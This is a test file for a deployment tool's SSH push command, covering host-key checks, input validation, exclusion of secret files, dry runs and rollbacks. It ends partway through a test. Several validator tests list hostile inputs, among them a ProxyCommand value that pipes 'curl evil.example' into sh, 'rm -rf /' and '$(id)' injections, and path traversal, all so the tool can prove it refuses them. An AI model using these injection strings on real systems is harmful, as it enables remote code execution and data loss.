// borgo deploy push, against a box that is a folder of this machine: ssh is a
// script that records what it was started with and runs the command here
// (test/fixtures-deploy/fake-ssh.ts), docker one that writes down what it was
// asked. No socket is opened and no real host is named.
import { afterAll, describe, expect, setDefaultTimeout, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { composeYml } from "../src/deploy";
import {
  checkHost,
  checkRemotePath,
  composeService,
  deployPush,
  diffManifests,
  isSecretFile,
  manifestOf,
  packRelease,
  parsePushArgv,
  previewOverride,
  prunable,
  PushError,
  readManifest,
  readState,
  readTree,
  RELEASE_ID,
  releaseId,
  remoteCommand,
  resolveTarget,
  scripts,
  sshArgv,
  sshFailure,
  sshTransport,
  type PushOptions,
} from "../src/deploy-push";
import { ERRORS } from "../src/errors";

const SECRET = "s3cr3t-VALUE-that-must-never-leave-0123456789abcdef";
const sh = Bun.which("sh");
const hasGit = Bun.which("git") !== null;
// the "box" runs sh scripts: where there is no sh (a bare Windows) these are skipped, and said so
const boxed = sh !== null && hasGit;

const roots: string[] = [];
afterAll(() => {
  for (const r of roots) rmSync(r, { recursive: true, force: true });
});

// a path sh and the patterns of the command both take: /c/Users/... on Windows
const posix = (p: string) => (process.platform === "win32" ? `/${p[0]!.toLowerCase()}${p.slice(2).replace(/\\/g, "/")}` : p);

const git = (dir: string, ...args: string[]) => {
  const r = Bun.spawnSync(["git", "-c", "user.name=test", "-c", "user.email=test@example.com", "-c", "core.autocrlf=false", "-c", "commit.gpgsign=false", ...args], { cwd: dir, stdout: "pipe", stderr: "pipe" });
  if (r.exitCode !== 0) throw new Error(`git ${args.join(" ")}: ${r.stderr.toString()}`);
  return r.stdout.toString();
};

type Box = {
  app: string;
  box: string;
  path: string;
  options: (extra?: Partial<PushOptions>) => PushOptions;
  push: (extra?: Partial<PushOptions>, env?: Record<string, string>) => Promise<{ code: number; out: string; error?: PushError }>;
  sshLog: () => string[][];
  dockerLog: () => string[];
  running: () => string;
  read: (rel: string) => string;
};

function makeBox(): Box {
  const root = mkdtempSync(join(tmpdir(), "borgo-push-"));
  roots.push(root);
  const app = join(root, "app");
  const box = join(root, "box");
  const bin = join(root, "bin");
  for (const d of [app, box, bin, join(app, "pages"), join(app, "node_modules", "x")]) mkdirSync(d, { recursive: true });
  // written with unix line ends whatever the checkout made of it: sh reads it
  writeFileSync(join(bin, "docker"), readFileSync(join(import.meta.dir, "fixtures-deploy", "docker"), "utf8").replace(/\r\n/g, "\n"));
  chmodSync(join(bin, "docker"), 0o755);
  writeFileSync(join(app, "package.json"), JSON.stringify({ name: "my-app", scripts: { start: "borgo start" } }));
  writeFileSync(join(app, "Dockerfile"), "FROM scratch\nCOPY . .\n");
  writeFileSync(join(app, "docker-compose.yml"), composeYml({ name: "my-app", port: "3000", apiPort: "3501", secret: "x".repeat(40), database: true, background: false }));
  writeFileSync(join(app, "pages", "index.tsx"), "export default () => <h1>one</h1>;\n");
  writeFileSync(join(app, ".gitignore"), "node_modules\n.env\ndist\n");
  writeFileSync(join(app, ".env"), `SESSION_SECRET=${SECRET}\n`);
  writeFileSync(join(app, "node_modules", "x", "index.js"), "module.exports = 1;\n");
  git(app, "init", "-q");
  git(app, "add", "-A");
  git(app, "commit", "-q", "-m", "one");
  const path = `${posix(box)}/srv/my-app`;
  const env = {
    FAKE_SSH_LOG: join(root, "ssh.log"),
    FAKE_DOCKER_LOG: posix(join(root, "docker.log")),
    FAKE_RUNNING: posix(join(root, "running")),
    FAKE_BIN: bin,
  };
  writeFileSync(env.FAKE_SSH_LOG, "");
  writeFileSync(join(root, "docker.log"), "");
  writeFileSync(join(root, "running"), "");
  const options = (extra: Partial<PushOptions> = {}): PushOptions => ({
    host: "deploy@box.test",
    path,
    remove: false,
    dryRun: false,
    allowDirty: false,
    acceptNewHostKey: false,
    rollback: false,
    list: false,
    unlock: false,
    keep: 5,
    wait: 30,
    ...extra,
  });
  let tick = 0;
  return {
    app,
    box,
    path,
    options,
    async push(extra = {}, more = {}) {
      const o = options(extra);
      const lines: string[] = [];
      try {
        // every push a second later than the one before: the ids are in order
        const now = new Date(Date.UTC(2026, 11, 24, 10, 0, tick++));
        const code = await deployPush(o, { dir: app, log: (l) => lines.push(l), now: () => now, transport: sshTransport(o, ["bun", join(import.meta.dir, "fixtures-deploy", "fake-ssh.ts")], 60_000, { ...process.env, ...env, ...more }) });
        return { code, out: lines.join("\n") };
      } catch (error) {
        if (!(error instanceof PushError)) throw error;
        return { code: 1, out: lines.join("\n"), error };
      }
    },
    sshLog: () =>
      readFileSync(env.FAKE_SSH_LOG, "utf8")
        .split("\n")
        .filter(Boolean)
        .map((l) => JSON.parse(l) as string[]),
    dockerLog: () => readFileSync(join(root, "docker.log"), "utf8").split("\n").filter(Boolean),
    running: () => readFileSync(join(root, "running"), "utf8").trim(),
    read: (rel) => readFileSync(join(box, "srv", "my-app", rel), "utf8").trim(),
  };
}

const edit = (b: Box, text: string, message: string) => {
  writeFileSync(join(b.app, "pages", "index.tsx"), `export default () => <h1>${text}</h1>;\n`);
  git(b.app, "commit", "-q", "-am", message);
};

// every file under dir, with its size: what a run that changes nothing leaves as it was
const snapshot = (dir: string): string[] => {
  const out: string[] = [];
  const walk = (d: string) => {
    for (const e of readdirSync(d, { withFileTypes: true })) {
      const p = join(d, e.name);
      if (e.isDirectory()) walk(p);
      else out.push(`${p} ${statSync(p).size}`);
    }
  };
  if (existsSync(dir)) walk(dir);
  return out.sort();
};

describe("what reaches a remote command line", () => {
  test("ssh is started with the host's key verified, no password asked and nothing forwarded", () => {
    const argv = sshArgv({ host: "deploy@box.test", acceptNewHostKey: false }, "true");
    const joined = argv.join(" ");
    expect(joined).toContain("StrictHostKeyChecking=yes");
    expect(joined).toContain("BatchMode=yes");
    expect(joined).toContain("ForwardAgent=no");
    expect(joined).toContain("ClearAllForwardings=yes");
    // the host is behind --, so that nothing in it is read as an option
    expect(argv.slice(-3)).toEqual(["--", "deploy@box.test", "true"]);
    expect(sshArgv({ host: "box.test", port: 2222, identity: "/home/me/.ssh/deploy", acceptNewHostKey: false }, "true").join(" ")).toContain("-p 2222 -i /home/me/.ssh/deploy -o IdentitiesOnly=yes");
  });
  test("there is no way to turn the check of the host's key off, and the looser setting is a flag", () => {
    for (const accept of [true, false]) {
      const joined = sshArgv({ host: "box.test", acceptNewHostKey: accept }, "true").join(" ");
      expect(joined).not.toMatch(/StrictHostKeyChecking=(no|off|false)/i);
      expect(joined).not.toContain("UserKnownHostsFile");
      expect(joined.includes("StrictHostKeyChecking=accept-new")).toBe(accept);
    }
    // and no argument of the command spells one
    for (const flag of ["--no-host-key-check", "--insecure", "--strict-host-key-checking=no", "-o", "-oStrictHostKeyChecking=no"]) {
      expect(parsePushArgv(["box.test", flag]).ok).toBe(false);
    }
  });
  test("a host that ssh or a shell would read as something else is refused before a connection", () => {
    for (const host of [
      "-oProxyCommand=curl evil.example|sh", "-F/tmp/x", "box.test -oProxyCommand=x", "box.test;rm -rf /", "box.test$(id)", "box.test`id`", "box.test|id", "box.test&id",
      "box.test\nid", "a b", "", "user@", "@box.test", "user@-box", "box.test/..", "box.test'", 'box.test"', "user:pw@box.test", "ssh://box.test", "box.test:22", "a@b@c",
    ]) {
      expect(() => checkHost(host), JSON.stringify(host)).toThrow(/BORGO_E8003/);
      expect(() => sshArgv({ host, acceptNewHostKey: false }, "true"), JSON.stringify(host)).toThrow(/BORGO_E8003/);
    }
    for (const host of ["box", "box.test", "deploy@box.test", "deploy@203.0.113.7", "my_user@box-1.internal.test"]) expect(checkHost(host)).toBe(host);
  });
  test("a path, a project, a preview and a release that a shell would read as more than a name are refused", () => {
    for (const path of ["/srv/app; rm -rf /", "/srv/$(id)", "/srv/`id`", "/srv/a b", "/srv/../etc", "/srv/./app", "/", "/srv", "srv/app", "/srv/app/", "/srv//app", "/srv/app'", '/srv/app"', "/srv/app\n", "/srv/app*", "/srv/~app", "/srv/app&", "C:/srv/app"]) {
      expect(() => checkRemotePath(path), JSON.stringify(path)).toThrow(/BORGO_E8003/);
    }
    expect(checkRemotePath("/srv/my-app")).toBe("/srv/my-app");
    expect(checkRemotePath("/home/deploy/apps/site_2.0")).toBe("/home/deploy/apps/site_2.0");
    for (const id of ["20261224100000-0123456789", "20261224100000-0123456789-dirty"]) expect(RELEASE_ID.test(id)).toBe(true);
    for (const id of ["", "../x", "20261224100000-0123456789; rm -rf /", "20261224100000-0123456789.part", "x", "20261224100000-$(id)", "20261224100000-012345\n"]) expect(RELEASE_ID.test(id)).toBe(false);
  });
  test("the scripts have no single quote, so the one argument they travel in cannot be closed", () => {
    const t = { path: "/srv/my-app", project: "my-app", composeFiles: ["docker-compose.yml"] };
    const id = "20261224100000-0123456789";
    for (const script of [scripts.state(t), scripts.prepare(t), scripts.upload(t, id), scripts.previewEnv(t), scripts.build(t, id), scripts.switchTo(t, id, 120, false), scripts.switchTo(t, id, 120, true), scripts.finish(t, [id]), scripts.unlock(t), scripts.removePreview(t)]) {
      expect(script).not.toContain("'");
      expect(remoteCommand(script).startsWith("sh -c '")).toBe(true);
    }
    expect(() => remoteCommand("echo 'x'")).toThrow();
  });
  test("what the box says of itself is read as text from another machine", () => {
    const s = readState(
      [
        "borgo:current=20261224100000-0123456789",
        "borgo:previous=20261224090000-0123456789; rm -rf /",
        "borgo:release=20261224100000-0123456789",
        "borgo:release=../../etc",
        "borgo:release=$(reboot)",
        "borgo:release=20261224090000-aaaaaaaaaa",
        "borgo:release=20261224110000-bbbbbbbbbb.part",
        "borgo:compose=2.29.1; id",
        "borgo:env=yes",
        "borgo:manifest-begin",
        '{"version":1,"id":"20261224100000-0123456789","commit":"0123456789","files":{"a.txt":"' + "a".repeat(64) + '"}}',
        "borgo:manifest-end",
      ].join("\n"),
    );
    // a line inside the manifest is the manifest's, and one that is not json makes it no manifest
    const inside = readState(["borgo:manifest-begin", "{}", "borgo:release=20261224120000-cccccccccc", "borgo:manifest-end"].join("\n"));
    expect(inside.releases).toEqual([]);
    expect(inside.manifest).toBeNull();
    expect(s.current).toBe("20261224100000-0123456789");
    expect(s.previous).toBe("");
    expect(s.releases).toEqual(["20261224090000-aaaaaaaaaa", "20261224100000-0123456789"]);
    expect(s.env).toBe(true);
    expect(s.composeVersion).toBe("2.29.1");
    expect(Object.keys(s.manifest!.files)).toEqual(["a.txt"]);
    for (const bad of ["", "{", "[]", '{"version":2}', '{"version":1,"id":"x; rm","commit":"a","files":{}}', '{"version":1,"id":"20261224100000-0123456789","commit":"a","files":{"a":"not a hash"}}', '{"version":1,"id":"20261224100000-0123456789","commit":"a","files":{"a":7}}']) {
      expect(readManifest(bad)).toBeNull();
    }
  });
  test("a release named by the box is never put into a command unless it is one", () => {
    // prunable works on what readState let through
    const state = readState("borgo:release=20261224090000-aaaaaaaaaa\nborgo:release=x; rm -rf /\n");
    const gone = prunable(state, ["20261224100000-0123456789"], 1);
    for (const id of gone) expect(RELEASE_ID.test(id)).toBe(true);
    expect(scripts.finish({ path: "/srv/a/b", project: "b", composeFiles: ["docker-compose.yml"] }, gone)).not.toContain("rm -rf /\n");
  });
});

describe("the arguments of borgo deploy push", () => {
  test("a host, and the options one at a time", () => {
    const p = parsePushArgv(["deploy@box.test", "--path", "/srv/x", "--dry-run", "--keep=3", "--wait", "60", "--port", "2222"]);
    expect(p.ok && p.options).toMatchObject({ host: "deploy@box.test", path: "/srv/x", dryRun: true, keep: 3, wait: 60, port: 2222, allowDirty: false, acceptNewHostKey: false });
    expect(parsePushArgv(["box", "--rollback", "--to", "20261224100000-0123456789"]).ok).toBe(true);
    expect(parsePushArgv(["box", "--preview", "pr-42", "--preview-port", "3101"]).ok).toBe(true);
  });
  test("what is not a push is said, not guessed", () => {
    for (const argv of [
      [], ["a", "b"], ["box", "--nope"], ["box", "--path"], ["box", "--path", "--dry-run"], ["box", "--keep", "0"], ["box", "--keep", "many"], ["box", "--wait", "1"],
      ["box", "--port", "70000"], ["box", "--to", "x"], ["box", "--remove"], ["box", "--preview-port", "3101"], ["box", "--rollback", "--list"], ["box", "--path", "/a/b", "--path", "/c/d"],
      ["box", "--dry-run=yes"], ["box", "--password", "x"], ["box", "--password=x"],
    ]) {
      expect(parsePushArgv(argv).ok, argv.join(" ")).toBe(false);
    }
  });
});

describe("what a push uploads", () => {
  test("a file that holds secrets by its name is never one of them", () => {
    for (const p of [".env", ".env.production", ".env.local", "config/.env", ".ENV", "deploy/id_ed25519", "id_rsa", "certs/site.pem", "tls.key", "store.p12"]) expect(isSecretFile(p), p).toBe(true);
    for (const p of [".env.example", ".env.sample", "env.ts", "pages/env.tsx", "id_rsa.pub", "keys.ts", "public/key.svg"]) expect(isSecretFile(p), p).toBe(false);
  });
  test.skipIf(!hasGit)("the files git lists, as they are: nothing it ignores, and no .env even when it is committed", () => {
    const b = makeBox();
    let tree = readTree(b.app);
    const paths = tree.files.map((f) => f.path);
    expect(paths).toEqual([".gitignore", "Dockerfile", "docker-compose.yml", "package.json", "pages/index.tsx"]);
    expect(tree.dirty).toBe(false);
    // a new file git does not ignore is part of the tree, and makes it dirty
    writeFileSync(join(b.app, "pages", "about.tsx"), "export default () => null;\n");
    tree = readTree(b.app);
    expect(tree.files.map((f) => f.path)).toContain("pages/about.tsx");
    expect(tree.dirty).toBe(true);
    // a .env somebody committed is still not uploaded, and is named
    git(b.app, "add", "-f", ".env");
    git(b.app, "add", "-A");
    git(b.app, "commit", "-q", "-m", "oops");
    tree = readTree(b.app);
    expect(tree.files.map((f) => f.path)).not.toContain(".env");
    expect(tree.skipped).toEqual([".env"]);
    for (const f of tree.files) expect(new TextDecoder().decode(f.bytes)).not.toContain(SECRET);
    expect(Buffer.from(Bun.gunzipSync(new Uint8Array(packRelease(tree.files, new Date())))).toString("latin1")).not.toContain(SECRET);
  });
  test.skipIf(!hasGit)("a folder that is no repository, or has no commit, is refused by its code", () => {
    const dir = mkdtempSync(join(tmpdir(), "borgo-push-nogit-"));
    roots.push(dir);
    // a ceiling, so that a repository above the temp folder is not taken for this one
    const before = process.env.GIT_CEILING_DIRECTORIES;
    process.env.GIT_CEILING_DIRECTORIES = join(dir, "..");
    try {
      expect(() => readTree(dir)).toThrow(/BORGO_E8001/);
      git(dir, "init", "-q");
      expect(() => readTree(dir)).toThrow(/BORGO_E8001/);
    } finally {
      if (before === undefined) delete process.env.GIT_CEILING_DIRECTORIES;
      else process.env.GIT_CEILING_DIRECTORIES = before;
    }
  });
  test.skipIf(!hasGit || process.platform === "win32")("a link that leads out of the app is refused", () => {
    const b = makeBox();
    symlinkSync("/etc/passwd", join(b.app, "passwd"));
    expect(() => readTree(b.app)).toThrow(/BORGO_E8010/);
    rmSync(join(b.app, "passwd"));
    symlinkSync("../../outside", join(b.app, "pages", "out"));
    expect(() => readTree(b.app)).toThrow(/BORGO_E8010/);
  });
  test.skipIf(sh === null)("the archive is one tar reads back, long paths included", () => {
    const long = `${"d".repeat(60)}/${"e".repeat(60)}/${"f".repeat(60)}.txt`;
    const files = [
      { path: "a.txt", mode: 0o644, bytes: new TextEncoder().encode("hello\n") },
      { path: "bin/run.sh", mode: 0o755, bytes: new TextEncoder().encode("#!/bin/sh\n") },
      { path: long, mode: 0o644, bytes: new Uint8Array(1500).fill(65) },
      { path: "empty", mode: 0o644, bytes: new Uint8Array() },
    ];
    const dir = mkdtempSync(join(tmpdir(), "borgo-push-tar-"));
    roots.push(dir);
    writeFileSync(join(dir, "r.tgz"), packRelease(files, new Date(0)));
    mkdirSync(join(dir, "out"));
    const r = Bun.spawnSync(["sh", "-c", `tar -xzf "${posix(join(dir, "r.tgz"))}" -C "${posix(join(dir, "out"))}"`], { stderr: "pipe" });
    expect(r.stderr.toString()).toBe("");
    expect(r.exitCode).toBe(0);
    expect(readFileSync(join(dir, "out", "a.txt"), "utf8")).toBe("hello\n");
    expect(statSync(join(dir, "out", ...long.split("/"))).size).toBe(1500);
    expect(statSync(join(dir, "out", "empty")).size).toBe(0);
    expect(() => packRelease([{ path: "x".repeat(300), mode: 0o644, bytes: new Uint8Array() }], new Date())).toThrow(/BORGO_E8010/);
  });
  test("the difference a dry run prints is the manifests'", () => {
    const tree = (files: Record<string, string>) => ({ commit: "0123456789", dirty: false, files: Object.entries(files).map(([path, text]) => ({ path, mode: 0o644, bytes: new TextEncoder().encode(text) })) });
    const one = manifestOf("20261224100000-0123456789", tree({ a: "1", b: "1", c: "1" }), new Date());
    const two = manifestOf("20261224100001-0123456789", tree({ a: "1", b: "2", d: "1" }), new Date());
    expect(diffManifests(one, two)).toEqual({ added: ["d"], changed: ["b"], removed: ["c"], same: 1 });
    expect(diffManifests(null, two).added).toEqual(["a", "b", "d"]);
    expect(readManifest(JSON.stringify(one))!.files).toEqual(one.files);
  });
  test("the releases taken away are the oldest, never the one that runs or the one before it", () => {
    const releases = ["1", "2", "3", "4", "5", "6"].map((n) => `2026122410000${n}-0123456789`);
    expect(prunable({ releases }, [releases[5]!, releases[4]!], 3)).toEqual(releases.slice(0, 3));
    expect(prunable({ releases }, [releases[5]!, releases[0]!], 2)).toEqual(releases.slice(1, 5));
    expect(prunable({ releases }, [releases[5]!, releases[0]!], 1)).toEqual(releases.slice(1, 5));
    expect(prunable({ releases }, [releases[5]!, ""], 50)).toEqual([]);
  });
});

describe("the target", () => {
  test("the app's folder and project by default, a preview under it with a project of its own", () => {
    const b = { dir: mkdtempSync(join(tmpdir(), "borgo-push-target-")) };
    roots.push(b.dir);
    const base = parsePushArgv(["box.test"]);
    if (!base.ok) throw new Error(base.reason);
    expect(() => resolveTarget(base.options, b.dir, "my-app")).toThrow(/BORGO_E8004/);
    writeFileSync(join(b.dir, "docker-compose.yml"), composeYml({ name: "my-app", port: "3000", apiPort: "3501", secret: null, database: false, background: false }));
    expect(() => resolveTarget(base.options, b.dir, "my-app")).toThrow(/Dockerfile/);
    writeFileSync(join(b.dir, "Dockerfile"), "FROM scratch\n");
    expect(resolveTarget(base.options, b.dir, "@scope/My App")).toEqual({ path: "/srv/scope-my-app", project: "scope-my-app", composeFiles: ["docker-compose.yml"] });
    expect(resolveTarget({ ...base.options, path: "/home/deploy/site" }, b.dir, "my-app").project).toBe("site");
    const preview = resolveTarget({ ...base.options, preview: "pr-42", previewPort: 3101 }, b.dir, "my-app");
    expect(preview).toEqual({ path: "/srv/my-app/previews/pr-42", project: "my-app-preview-pr-42", composeFiles: ["docker-compose.yml", ".borgo-deploy/preview.yml"], preview: { name: "pr-42", port: 3101, service: "app", containerPort: 3000 } });
    for (const bad of [{ preview: "PR 42", previewPort: 3101 }, { preview: "../x", previewPort: 3101 }, { preview: "pr-42" }, { preview: "pr-42", previewPort: 3000 }, { project: "My App" }, { project: "a;b" }, { path: "/srv/x y" }]) {
      expect(() => resolveTarget({ ...base.options, ...bad }, b.dir, "my-app"), JSON.stringify(bad)).toThrow(/BORGO_E8003/);
    }
  });
  test("the service and its port are read from the compose file deploy init writes", () => {
    expect(composeService(composeYml({ name: "a", port: "8080", apiPort: "3501", secret: "x".repeat(40), database: true, background: false }))).toEqual({ service: "app", containerPort: 8080 });
    expect(composeService('services:\n  db:\n    image: postgres\n  web:\n    build: .\n    ports:\n      - "127.0.0.1:3000:3000"\n')).toEqual({ service: "web", containerPort: 3000 });
    expect(composeService("services:\n  web:\n    image: x\n")).toBeNull();
    expect(composeService("nothing")).toBeNull();
    const yml = previewOverride("app", 3101, 3000);
    expect(yml).toContain('- "127.0.0.1:3101:3000"');
    expect(yml).toContain("ports: !override");
    expect(yml).toContain('BORGO_NOINDEX: "1"');
  });
});

describe("ssh that will not connect", () => {
  test("an unknown or changed key is a refusal that names the fix, and never the way around it", () => {
    const unknown = sshFailure("box.test", { code: 255, stdout: "", stderr: "Host key verification failed." })!;
    expect(unknown.code).toBe("BORGO_E8005");
    expect(unknown.message).toContain("--accept-new-host-key");
    const changed = sshFailure("box.test", { code: 255, stdout: "", stderr: "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key verification failed." })!;
    expect(changed.code).toBe("BORGO_E8005");
    expect(changed.message).not.toContain("--accept-new-host-key");
    for (const e of [unknown, changed]) expect(e.message).not.toMatch(/StrictHostKeyChecking|UserKnownHostsFile=\/dev\/null/);
    expect(sshFailure("box.test", { code: 255, stdout: "", stderr: "Permission denied (publickey)." })!.code).toBe("BORGO_E8006");
    expect(sshFailure("box.test", { code: 1, stdout: "", stderr: "x" })).toBeNull();
  });
  test("every code is in the registry", () => {
    for (const n of ["8001", "8002", "8003", "8004", "8005", "8006", "8007", "8008", "8009", "8010", "8011", "8012"]) expect(ERRORS[`BORGO_E${n}`], n).toBeDefined();
  });
});

// each push is five runs of the stand-in ssh, and a process start is slow on some machines
setDefaultTimeout(120_000);

describe.skipIf(!boxed)("a push, end to end, against a box that is a folder", () => {
  test("the first push: the tree unpacked whole, built, started, and named current", async () => {
    const b = makeBox();
    const r = await b.push();
    expect(r.error?.message).toBeUndefined();
    expect(r.code).toBe(0);
    const id = b.read("current");
    expect(RELEASE_ID.test(id)).toBe(true);
    expect(b.running()).toBe(id);
    expect(readdirSync(join(b.box, "srv", "my-app", "releases"))).toEqual([id]);
    const release = join(b.box, "srv", "my-app", "releases", id);
    expect(readFileSync(join(release, "pages", "index.tsx"), "utf8")).toContain("one");
    // what git ignores did not travel, and neither did the .env
    expect(existsSync(join(release, "node_modules"))).toBe(false);
    expect(existsSync(join(release, ".env"))).toBe(false);
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(false);
    // built before it was started, under the project the folder names
    const docker = b.dockerLog().filter((l) => !l.includes("version"));
    expect(docker).toEqual([`${id} docker compose -p my-app -f docker-compose.yml build`, `${id} docker compose -p my-app -f docker-compose.yml up -d --remove-orphans --wait --wait-timeout 30`]);
    expect(r.out).toContain("the first here");
    expect(r.out).toContain(".env is not on the box");
  });

  test("nothing secret is in an argument, in the output or on the box", async () => {
    const b = makeBox();
    // a .env committed by mistake, and a key beside it
    writeFileSync(join(b.app, "deploy.pem"), `-----BEGIN PRIVATE KEY-----\n${SECRET}\n`);
    git(b.app, "add", "-f", ".env", "deploy.pem");
    git(b.app, "commit", "-q", "-m", "oops");
    const r = await b.push();
    expect(r.code).toBe(0);
    expect(r.out).not.toContain(SECRET);
    expect(r.out).toContain("never uploaded: .env");
    expect(r.out).toContain("never uploaded: deploy.pem");
    for (const argv of b.sshLog()) {
      expect(argv.join(" ")).not.toContain(SECRET);
      expect(argv.join(" ")).toContain("StrictHostKeyChecking=yes");
      expect(argv.join(" ")).toContain("BatchMode=yes");
      expect(argv[argv.indexOf("--") + 1]).toBe("deploy@box.test");
    }
    for (const line of snapshot(b.box)) {
      const file = line.slice(0, line.lastIndexOf(" "));
      expect(readFileSync(file, "latin1").includes(SECRET), file).toBe(false);
    }
  });

  test("the box's own .env is what compose is given, and it is never part of a release", async () => {
    const b = makeBox();
    mkdirSync(join(b.box, "srv", "my-app"), { recursive: true });
    writeFileSync(join(b.box, "srv", "my-app", ".env"), "SESSION_SECRET=the-box-own-secret-0123456789abcdef\n");
    const r = await b.push();
    expect(r.code).toBe(0);
    const id = b.read("current");
    expect(b.dockerLog().at(-1)).toBe(`${id} docker compose --env-file ${b.path}/.env -p my-app -f docker-compose.yml up -d --remove-orphans --wait --wait-timeout 30`);
    expect(existsSync(join(b.box, "srv", "my-app", "releases", id, ".env"))).toBe(false);
    expect(r.out).not.toContain("the-box-own-secret");
    expect(r.out).not.toContain("is not on the box");
  });

  test("a tree with uncommitted changes is refused before a connection, unless told", async () => {
    const b = makeBox();
    writeFileSync(join(b.app, "pages", "index.tsx"), "export default () => <h1>not committed</h1>;\n");
    const refused = await b.push();
    expect(refused.error?.code).toBe("BORGO_E8002");
    expect(refused.error!.message).toContain("pages/index.tsx");
    expect(b.sshLog()).toEqual([]);
    expect(existsSync(join(b.box, "srv"))).toBe(false);
    const told = await b.push({ allowDirty: true });
    expect(told.code).toBe(0);
    const id = b.read("current");
    expect(id.endsWith("-dirty")).toBe(true);
    expect(readFileSync(join(b.box, "srv", "my-app", "releases", id, "pages", "index.tsx"), "utf8")).toContain("not committed");
    expect(told.out).toContain("uncommitted");
  });

  test("a dry run says exactly what would change, and changes nothing", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const first = b.read("current");
    edit(b, "two", "two");
    writeFileSync(join(b.app, "pages", "about.tsx"), "export default () => null;\n");
    rmSync(join(b.app, ".gitignore"));
    writeFileSync(join(b.app, ".git", "info", "exclude"), "node_modules\n.env\n");
    git(b.app, "add", "-A");
    git(b.app, "commit", "-q", "-m", "three");
    const before = snapshot(b.box);
    const dockerBefore = b.dockerLog().length;
    const sshBefore = b.sshLog().length;
    const r = await b.push({ dryRun: true });
    expect(r.error?.message).toBeUndefined();
    expect(r.out).toContain("    + pages/about.tsx");
    expect(r.out).toContain("    ~ pages/index.tsx");
    expect(r.out).toContain("    - .gitignore");
    expect(r.out).not.toContain("+ Dockerfile");
    expect(r.out).toContain(`after ${first}`);
    expect(r.out).toContain(`current: ${first} -> `);
    expect(r.out).toContain("docker compose -p my-app -f docker-compose.yml build");
    expect(r.out).toContain("nothing was changed");
    // one connection, to read; nothing written, nothing locked, docker not asked
    expect(b.sshLog().length).toBe(sshBefore + 1);
    expect(snapshot(b.box)).toEqual(before);
    expect(b.dockerLog().length).toBe(dockerBefore);
    expect(b.read("current")).toBe(first);
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(false);
    // and the real push then does what was said
    const real = await b.push();
    expect(real.code).toBe(0);
    const id = b.read("current");
    expect(existsSync(join(b.box, "srv", "my-app", "releases", id, "pages", "about.tsx"))).toBe(true);
    expect(existsSync(join(b.box, "srv", "my-app", "releases", id, ".gitignore"))).toBe(false);
    expect(b.read("previous")).toBe(first);
  });

  test("a build that fails changes nothing that runs, and leaves no half release", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const first = b.read("current");
    writeFileSync(join(b.app, "FAIL_BUILD"), "");
    git(b.app, "add", "-A");
    git(b.app, "commit", "-q", "-m", "breaks the build");
    const r = await b.push();
    expect(r.error?.code).toBe("BORGO_E8012");
    expect(r.error!.message).toContain("boom");
    expect(r.error!.message).toContain("nothing that runs there was changed");
    expect(b.read("current")).toBe(first);
    expect(b.running()).toBe(first);
    expect(readdirSync(join(b.box, "srv", "my-app", "releases"))).toEqual([first]);
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(false);
    expect(b.dockerLog().some((l) => l.includes(" up ") && !l.startsWith(first))).toBe(false);
  });

  test("a release that does not come up healthy is stopped, and the one before it started again", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const first = b.read("current");
    writeFileSync(join(b.app, "FAIL_UP"), "");
    git(b.app, "add", "-A");
    git(b.app, "commit", "-q", "-m", "boots unhealthy");
    const r = await b.push();
    expect(r.error?.code).toBe("BORGO_E8009");
    expect(r.error!.message).toContain(`${first} started again`);
    expect(r.error!.message).toContain("unhealthy");
    // current was never moved: it names a release only once that release is up
    expect(b.read("current")).toBe(first);
    expect(b.running()).toBe(first);
    expect(b.dockerLog().at(-1)).toBe(`${first} docker compose -p my-app -f docker-compose.yml up -d --remove-orphans --wait --wait-timeout 30 --build`);
    expect(readdirSync(join(b.box, "srv", "my-app", "releases"))).toEqual([first]);
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(false);
  });

  test("a first release that does not come up is stopped, and nothing is named current", async () => {
    const b = makeBox();
    writeFileSync(join(b.app, "FAIL_UP"), "");
    git(b.app, "add", "-A");
    git(b.app, "commit", "-q", "-m", "boots unhealthy");
    const r = await b.push();
    expect(r.error?.code).toBe("BORGO_E8009");
    expect(r.error!.message).toContain("no release before it");
    expect(existsSync(join(b.box, "srv", "my-app", "current"))).toBe(false);
    expect(b.running()).toBe("");
    expect(b.dockerLog().at(-1)).toContain(" down ");
  });

  test("--rollback starts the release before, and again goes forward", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const first = b.read("current");
    const nothing = await b.push({ rollback: true });
    expect(nothing.error?.code).toBe("BORGO_E8011");
    edit(b, "two", "two");
    expect((await b.push()).code).toBe(0);
    const second = b.read("current");
    expect(second).not.toBe(first);
    const dry = await b.push({ rollback: true, dryRun: true });
    expect(dry.out).toContain(`${second} -> ${first}`);
    expect(b.read("current")).toBe(second);
    const back = await b.push({ rollback: true });
    expect(back.error?.message).toBeUndefined();
    expect(b.read("current")).toBe(first);
    expect(b.read("previous")).toBe(second);
    expect(b.running()).toBe(first);
    expect(b.dockerLog().at(-1)).toContain(`${first} docker compose -p my-app -f docker-compose.yml up -d --remove-orphans --wait --wait-timeout 30 --build`);
    const forward = await b.push({ rollback: true });
    expect(forward.code).toBe(0);
    expect(b.read("current")).toBe(second);
    const to = await b.push({ rollback: true, to: "20200101000000-0123456789" });
    expect(to.error?.code).toBe("BORGO_E8011");
    const list = await b.push({ list: true });
    expect(list.out).toContain(`* ${second}  current`);
    expect(list.out).toContain(`  ${first}  previous`);
  });

  test("two pushes at once: the second is refused and changes nothing; --unlock removes a lock left behind", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const first = b.read("current");
    mkdirSync(join(b.box, "srv", "my-app", ".deploy-lock"));
    edit(b, "two", "two");
    const r = await b.push();
    expect(r.error?.code).toBe("BORGO_E8008");
    expect(b.read("current")).toBe(first);
    expect(readdirSync(join(b.box, "srv", "my-app", "releases"))).toEqual([first]);
    // the lock is the other push's: a refused one does not take it away
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(true);
